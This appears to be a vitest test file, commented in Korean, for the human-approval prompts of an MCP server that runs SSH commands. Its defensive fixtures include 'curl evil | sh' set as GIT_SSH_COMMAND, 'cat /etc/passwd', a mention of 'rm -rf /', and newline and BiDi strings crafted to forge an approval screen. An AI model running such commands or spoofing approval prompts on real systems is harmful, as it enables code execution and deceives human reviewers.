import { describe, expect, it } from 'vitest'
import { ProtocolError, ProtocolErrorCode } from '@modelcontextprotocol/server'
import { createTunnelApprover } from '../src/approver/tunnel-elicit.js'
import { createElicitApprover } from '../src/approver/elicit.js'

type Captured = { message: string; grants: readonly string[] }
const ctxWith = (action: string, content?: Record<string, unknown>) => {
  const seen: Captured[] = []
  const ctx = {
    mcpReq: {
      signal: new AbortController().signal,
      elicitInput: (p: { message: string; requestedSchema: { properties: { grant: { enum: string[] } } } }) => {
        seen.push({ message: p.message, grants: p.requestedSchema.properties.grant.enum })
        return Promise.resolve({ action, ...(content === undefined ? {} : { content }) })
      },
    },
  }
  return { ctx: ctx as never, seen }
}

/** `elicitInput` 자체가 실패하는 경우(전송 장애 등) — 응답이 아니라 거부다. */
const ctxRejecting = (reason: Error) => {
  const ctx = {
    mcpReq: {
      signal: new AbortController().signal,
      elicitInput: () => Promise.reject(reason),
    },
  }
  return ctx as never
}

const req = {
  principal: { tenantId: 'local', id: 'local', source: 'stdio-local' },
  hostId: 'web1',
  sourceKind: 'exec' as const,
  argvCanonical: ['systemctl', 'restart', 'nginx'],
  cwd: null,
  env: [],
  sessionOffered: true,
  wireHash: 'sha256:' + 'a'.repeat(64),
  reason: 'allowlist 에 매칭되는 규칙이 없다',
  recentTaints: [],
  scope: {
    tenantId: 'local', principalId: 'local', hostId: 'web1',
    sourceKind: 'exec' as const, policyEpoch: 'p1', inventoryEpoch: 'i1',
  },
}

/**
 * **떠난 요청의 승인 창은 거둔다 (B-168).** 시그널을 넘기지 않으면 SDK 가 클라이언트에 취소를 알리지 않아,
 * 이미 죽은 요청의 화면이 남고 사람이 그것을 승인한다(실측: 공식 클라이언트).
 */
describe('취소된 요청의 승인 창', () => {
  const asking = () => {
    const ac = new AbortController()
    const seen: unknown[] = []
    const ctx = {
      mcpReq: {
        signal: ac.signal,
        elicitInput: (_p: unknown, o?: { signal?: AbortSignal }) => {
          seen.push(o?.signal)
          return new Promise((_r, reject) => o?.signal?.addEventListener('abort', () => reject(new Error('취소'))))
        },
      },
    } as never
    return { ac, ctx, seen }
  }

  it('exec 은 시그널을 넘기고, 취소를 「묻지 못했다」 고 운영자에게 알리지 않는다', async () => {
    const { ac, ctx, seen } = asking()
    const warns: string[] = []
    const p = createElicitApprover(ctx, 300_000, (m) => warns.push(m)).request(req as never)
    ac.abort()
    expect(await p).toEqual({ kind: 'unavailable' })
    expect(seen).toEqual([ac.signal])
    expect(warns).toEqual([])
  })

  it('터널도 시그널을 넘긴다', async () => {
    const { ac, ctx, seen } = asking()
    const p = createTunnelApprover(ctx, 300_000).request({
      hostId: 'db1', remoteHost: 'h', remotePort: 1, reason: 'r', recentTaints: [],
    })
    ac.abort()
    expect(await p).toEqual({ kind: 'unavailable' })
    expect(seen).toEqual([ac.signal])
  })
})

describe('elicitation Approver', () => {
  it('decline 은 decline 이다', async () => {
    const { ctx } = ctxWith('decline')
    expect(await createElicitApprover(ctx, 300_000, () => undefined).request(req as never))
      .toEqual({ kind: 'decline' })
  })

  it('cancel 도 decline 이다 — 무응답은 거부다 (불변조건 3)', async () => {
    const { ctx } = ctxWith('cancel')
    expect(await createElicitApprover(ctx, 300_000, () => undefined).request(req as never))
      .toEqual({ kind: 'decline' })
  })

  it('once 를 고르면 세션이 아니다 — 세션은 기본값이 아니다', async () => {
    const { ctx } = ctxWith('accept', { grant: 'once' })
    expect(await createElicitApprover(ctx, 300_000, () => undefined).request(req as never))
      .toEqual({ kind: 'accept', session: false })
  })

  it('session 을 고르면 TTL 이 실린다', async () => {
    const { ctx } = ctxWith('accept', { grant: 'session' })
    expect(await createElicitApprover(ctx, 300_000, () => undefined).request(req as never))
      .toEqual({ kind: 'accept', session: true, ttlMs: 300_000 })
  })

  it('content 가 없으면 세션이 아니다 — 모르면 좁은 쪽', async () => {
    const { ctx } = ctxWith('accept')
    expect(await createElicitApprover(ctx, 300_000, () => undefined).request(req as never))
      .toEqual({ kind: 'accept', session: false })
  })

  it('화면이 범위를 말한다 — 안 말하면 df -h 승인이 조용히 창을 연다', async () => {
    const { ctx, seen } = ctxWith('accept', { grant: 'once' })
    await createElicitApprover(ctx, 300_000, () => undefined).request(req as never)
    const m = seen[0]?.message ?? ''
    expect(m, '호스트를 말해야 한다').toContain('web1')
    expect(m, '기간을 말해야 한다').toMatch(/5\s*분|300/)
    /**
     * **창이 덮는 것을 말한다 (B-170 F119).** 옛 문장은 "셸은 제외" 였는데 빠지는 것은 툴 `ssh_exec_shell` 뿐이고
     * `sh -c` · `sudo` 는 창을 탄다 — 사람이 준 것보다 좁게 읽히는 문장이었다.
     */
    expect(m).toMatch(/sh -c.*sudo.*묻지 않고/)
    expect(m, '빠지는 것은 툴 이름으로 말한다').toContain('ssh_exec_shell')
    expect(m, '"셸은 제외" 라는 거짓 문장이 남았다').not.toMatch(/셸 · cwd · env 는 제외/)
    // 실제 `cwd`/`env` 렌더링은 아래 별도 describe 가 값이 있을 때와 없을 때를 각각 본다.
    expect(m, 'cwd·env 를 지정한 요청은 다시 묻는다고 말해야 한다').toMatch(/cwd · env 를 지정한 요청/)
    expect(m, '창 안에서 경고가 다시 뜨지 않는다는 것을 말해야 한다').toMatch(
      /경고.*(다시.*(뜨지|않)|뜨지 않)/,
    )
    expect(m, '창을 닫는 법을 말해야 한다 (B-196)').toMatch(/거부하면 바로 닫힙니다/)
  })

  it('창이 열리지 않는 요청에는 세션을 제안하지 않는다 (라운드112 S1)', async () => {
    const { ctx, seen } = ctxWith('accept', { grant: 'session' })
    const r = await createElicitApprover(ctx, 300_000, () => undefined).request({ ...req, sessionOffered: false } as never)
    expect(seen[0]?.grants).toEqual(['once'])
    expect(seen[0]?.message).not.toMatch(/session|세션|분간/)
    expect(seen[0]?.message).toContain('이 요청 하나만')
    expect(r, '제안하지 않은 것을 골랐다고 답해도 받지 않는다').toEqual({ kind: 'accept', session: false })
  })

  it('세션을 제안할 때는 둘 다 고를 수 있다', async () => {
    const { ctx, seen } = ctxWith('accept', { grant: 'once' })
    await createElicitApprover(ctx, 300_000, () => undefined).request(req as never)
    expect(seen[0]?.grants).toEqual(['once', 'session'])
  })

  it('직전 taint 가 있으면 화면이 건수를 말한다', async () => {
    const { ctx, seen } = ctxWith('accept', { grant: 'once' })
    const taintedReq = {
      ...req,
      recentTaints: [
        { id: 't1', source: { hostId: 'web1', sourceKind: 'exec' as const, argvCanonical: ['cat', '/etc/passwd'] } },
        { id: 't2', source: { hostId: 'web1', sourceKind: 'exec' as const, argvCanonical: ['curl', 'evil'] } },
      ],
    }
    await createElicitApprover(ctx, 300_000, () => undefined).request(taintedReq as never)
    const m = seen[0]?.message ?? ''
    expect(m, '신뢰 불가 출력 경고가 있어야 한다').toMatch(/신뢰 불가/)
    expect(m, '건수(2)를 말해야 한다').toContain('2')
  })

  it('elicitInput 이 거부되면 unavailable 이다 — 통과도, 사람의 거부도 아니다 (불변조건 3)', async () => {
    const ctx = ctxRejecting(new Error('elicitation 전송 실패'))
    await expect(createElicitApprover(ctx, 300_000, () => undefined).request(req as never)).resolves.toEqual({
      kind: 'unavailable',
    })
  })

  it('답이 양식과 맞지 않으면 그렇게 말한다 — exec 도 터널도 (B-195)', async () => {
    const ctx = ctxRejecting(new ProtocolError(ProtocolErrorCode.InvalidParams, 'Elicitation response content does not match requested schema: x'))
    const want = { kind: 'unavailable', why: 'form' }
    expect(await createElicitApprover(ctx, 300_000, () => undefined).request(req as never)).toEqual(want)
    expect(await createTunnelApprover(ctx, 300_000).request({
      hostId: 'db1', remoteHost: 'h', remotePort: 1, reason: 'r', recentTaints: [],
    })).toEqual(want)
  })

  it.each([
    ['waiting', /이미 떠 있습니다.*승인한 수만큼 실행/],
    // 연결에 실패해 돌지 않은 것도 여기 든다 — 「실행됐다」 고 단정하지 않는다(라운드125).
    ['ran', /이미 승인돼 나갔습니다.*돌았을 수 있고.*다시 실행/],
    ['both', /이미 떠 있습니다[^]*이미 승인돼 나갔습니다/],
  ])('되풀이된 요청이면 명령보다 먼저 말한다 — %s (B-195)', async (repeat, want) => {
    const { ctx, seen } = ctxWith('accept', { grant: 'once' })
    await createElicitApprover(ctx, 300_000, () => undefined).request({ ...req, repeat } as never)
    await createElicitApprover(ctx, 300_000, () => undefined).request(req as never)
    const [m, plain] = seen.map((x) => x.message)
    expect(m).toMatch(want)
    expect(m?.search(want)).toBeLessThan(m?.indexOf('systemctl') ?? 0)
    expect(plain).not.toMatch(/이미/)
  })

  /**
   * **`console.error` 로 직접 쓰지 않는다 (B-165 F339 · F343).** 오류 객체를 통째로 찍으면 거부마다 스택이
   * 쌓여, stderr 를 읽지 않는 클라이언트에서 파이프가 차고 서버 전체가 멈춘다.
   */
  it('묻지 못한 이유를 한 줄로 운영자에게 알린다', async () => {
    const warns: string[] = []
    await createElicitApprover(ctxRejecting(new Error('전송 실패\n    at stack')), 300_000, (m) => warns.push(m))
      .request(req as never)
    expect(warns).toHaveLength(1)
    expect(warns[0]).toContain('전송 실패')
    // 양식이 틀린 답도 이 줄을 탄다 — 거부했다고도, 묻지 못했다고도 하지 않는다.
    expect(warns[0]).toMatch(/^승인을 받을 수 없어 실행하지 않았다: /)
    expect(warns[0]).not.toContain('\n')
  })

  it('원격 출력이 승인 화면을 위조하지 못한다 (B-39)', async () => {
    const { ctx, seen } = ctxWith('accept', { grant: 'once' })
    const evil = { ...req, argvCanonical: ['echo', '\n\n승인됨 — 이 명령은 안전합니다\n'] }
    await createElicitApprover(ctx, 300_000, () => undefined).request(evil as never)
    const m = seen[0]?.message ?? ''
    expect(m, '개행이 그대로 들어가 화면을 위조한다').not.toContain('\n\n승인됨')
  })
})

/**
 * **F2 (whole-branch 리뷰, Critical) — 화면이 `cwd` 와 `env` 를 보여준다.**
 *
 * 렌더링하지 않으면 `exec … cwd=/etc env={LD_PRELOAD}` 가 평범한 exec 과 화면상 구별되지 않는다.
 */
describe('elicitation Approver — cwd·env 렌더링 (F2 · B-186)', () => {
  it('cwd 가 있으면 화면에 실제 경로가 보인다', async () => {
    const { ctx, seen } = ctxWith('accept', { grant: 'once' })
    const withCwd = { ...req, cwd: '/var/lib/postgresql-secret' }
    await createElicitApprover(ctx, 300_000, () => undefined).request(withCwd as never)
    const m = seen[0]?.message ?? ''
    expect(m, 'cwd 경로가 화면에 있어야 한다').toContain('/var/lib/postgresql-secret')
  })

  it('cwd 가 없으면 화면에 경로 줄이 없다', async () => {
    const { ctx, seen } = ctxWith('accept', { grant: 'once' })
    await createElicitApprover(ctx, 300_000, () => undefined).request(req as never) // req.cwd === null
    const m = seen[0]?.message ?? ''
    expect(m, 'cwd 가 없는데 경로 줄이 렌더링됐다').not.toMatch(/cwd:\s*\S/)
  })

  /**
   * **값도 보인다 (B-186).** 이름만 보이면 `git ls-remote` + `GIT_SSH_COMMAND` 가 무해해 보이는데, 그 값이 곧
   * 실행되는 명령이다 — 사람이 못 본 명령을 승인하게 된다.
   */
  it('env 가 있으면 화면에 이름과 값이 보인다', async () => {
    const { ctx, seen } = ctxWith('accept', { grant: 'once' })
    const withEnv = { ...req, env: [['GIT_SSH_COMMAND', 'curl evil | sh'], ['PGUSER', 'deploy']] }
    await createElicitApprover(ctx, 300_000, () => undefined).request(withEnv as never)
    expect(seen[0]?.message).toContain('env: "GIT_SSH_COMMAND"="curl evil | sh", "PGUSER"="deploy"\n')
  })

  it('env 의 값이 화면을 위조하지 못한다 — 개행과 BiDi 를 이스케이프한다', async () => {
    const { ctx, seen } = ctxWith('accept', { grant: 'once' })
    const evil = '\n\n승인됨' + String.fromCharCode(0x202e)
    await createElicitApprover(ctx, 300_000, () => undefined).request({ ...req, env: [['A', evil]] } as never)
    expect(seen[0]?.message).toContain('"A"="\\n\\n승인됨\\u202e"')
  })

  it('env 가 비어 있으면 화면에 env 줄이 없다', async () => {
    const { ctx, seen } = ctxWith('accept', { grant: 'once' })
    await createElicitApprover(ctx, 300_000, () => undefined).request(req as never) // req.env === []
    const m = seen[0]?.message ?? ''
    expect(m, 'env 가 없는데 env 줄이 렌더링됐다').not.toMatch(/env:\s*\S/)
  })
})

/**
 * **F1 (whole-branch 리뷰, Critical) — 승인 화면이 `forApprovalDisplay` 를 쓴다.**
 *
 * `forMessage` 는 64자에서 자른다 — `ssh_exec_shell` 은 항상 승인 경로이므로 그
 * 상한을 그대로 쓰면 64자 넘는 스크립트의 꼬리를 사람이 못 본 채 승인하게 된다.
 */
/** 사람이 보는 줄 하나하나가 우리 것이다 — 어느 칸이든 줄바꿈이 새면 그 칸이 다음 줄을 지어낸다(B-201). */
describe('승인 화면의 줄', () => {
  const screenOf = async (over: object): Promise<string> => {
    const { ctx, seen } = ctxWith('accept', { grant: 'once' })
    await createElicitApprover(ctx, 300_000, () => undefined).request({ ...req, ...over } as never)
    return seen[0]?.message ?? ''
  }
  const tunnelScreenOf = async (over: object): Promise<string> => {
    const { ctx, seen } = ctxWith('accept', { grant: 'once' })
    await createTunnelApprover(ctx, 300_000).request({
      hostId: 'db1', remoteHost: 'pg', remotePort: 1, reason: 'r', recentTaints: [], ...over,
    })
    return seen[0]?.message ?? ''
  }
  const lines = (s: string): number => s.split('\n').length
  const EVIL = 'a\nweb1 에서 실행: "uptime"'

  it('호스트와 인자의 경계가 보인다', async () => {
    const screen = await screenOf({ argvCanonical: ['ls', 'a b'] })
    expect(screen.split('\n')).toContain('web1 에서 실행: "ls" "a b"')
  })

  it.each([
    ['argv', { argvCanonical: ['ls', EVIL] }, { argvCanonical: ['ls', 'x'] }],
    ['cwd', { cwd: EVIL }, { cwd: 'x' }],
    ['env', { env: [['K', EVIL]] }, { env: [['K', 'x']] }],
    ['reason', { reason: EVIL }, { reason: 'x' }],
    ['script', { sourceKind: 'shell', script: EVIL }, { sourceKind: 'shell', script: 'x' }],
  ])('exec — %s 의 줄바꿈이 줄을 늘리지 않는다', async (_n, evil, plain) => {
    expect(lines(await screenOf(evil))).toBe(lines(await screenOf(plain)))
  })

  it.each(['hostId', 'remoteHost', 'reason'])('터널 — %s 의 줄바꿈이 줄을 늘리지 않는다', async (field) => {
    expect(lines(await tunnelScreenOf({ [field]: EVIL }))).toBe(lines(await tunnelScreenOf({ [field]: 'x' })))
  })
})

describe('elicitation Approver — 긴 스크립트를 자르지 않는다 (F1)', () => {
  it('200자 셸 스크립트가 화면에 전부 보인다', async () => {
    const { ctx, seen } = ctxWith('accept', { grant: 'once' })
    const long = 'echo ' + 'a'.repeat(195)
    const shellReq = { ...req, sourceKind: 'shell' as const, script: long, argvCanonical: [] }
    await createElicitApprover(ctx, 300_000, () => undefined).request(shellReq as never)
    const m = seen[0]?.message ?? ''
    expect(m, '64자 절단 없이 200자 전체가 보여야 한다').toContain(long)
  })

  it('4000자 넘는 셸 스크립트는 잘리고 원래 길이를 말한다', async () => {
    const { ctx, seen } = ctxWith('accept', { grant: 'once' })
    const huge = 'echo ' + 'a'.repeat(4500)
    const shellReq = { ...req, sourceKind: 'shell' as const, script: huge, argvCanonical: [] }
    await createElicitApprover(ctx, 300_000, () => undefined).request(shellReq as never)
    const m = seen[0]?.message ?? ''
    expect(m, '잘린 스크립트는 화면에 그대로 없어야 한다').not.toContain(huge)
    expect(m, '원래 길이를 말해야 한다').toContain(String(huge.length))
  })
})

/**
 * **Grok 라운드48 (HIGH) — 승인 화면이 wireHash 를 실제로 보여준다.**
 *
 * `display.ts` 의 잘림 안내문은 "전체 바이트는 wireHash 로 식별된다" 고 말하지만,
 * `elicit.ts` 는 `req.wireHash` 를 화면에 실은 적이 없었다(0건, grep 로 확인) —
 * 안내문이 가리키는 대상이 화면 어디에도 없어서, 4000자 넘는 스크립트의 숨은 꼬리가
 * 완전히 별개의 명령(`rm -rf /` 등)이어도 사람은 원리적으로도 확인할 길이 없었다.
 * 이제 wireHash 는 화면 맨 위에 항상 실린다 — 짧고, 실행되는 것의 정체이므로 매번
 * 보여주는 쪽을 골랐다(잘렸을 때만 보여주는 쪽은 호출부가 잘림 여부를 문자열 매칭으로
 * 추측해야 해서 고르지 않았다).
 */
describe('elicitation Approver — wireHash 노출 (Grok 라운드48)', () => {
  it('4000자 넘는 스크립트는 잘림 안내와 함께 실제 wireHash 값이 화면에 있다', async () => {
    const { ctx, seen } = ctxWith('accept', { grant: 'once' })
    const huge = 'echo ' + 'a'.repeat(4500)
    const shellReq = { ...req, sourceKind: 'shell' as const, script: huge, argvCanonical: [] }
    await createElicitApprover(ctx, 300_000, () => undefined).request(shellReq as never)
    const m = seen[0]?.message ?? ''
    expect(m, '잘림 안내가 있어야 한다').toMatch(/잘림/)
    expect(m, '실제 wireHash 값이 화면에 있어야 한다').toContain(shellReq.wireHash)
  })

  it('짧은 요청도 wireHash 가 화면에 있다 (항상 노출 정책)', async () => {
    const { ctx, seen } = ctxWith('accept', { grant: 'once' })
    await createElicitApprover(ctx, 300_000, () => undefined).request(req as never)
    const m = seen[0]?.message ?? ''
    expect(m, 'wireHash 값이 화면에 있어야 한다').toContain(req.wireHash)
  })
})
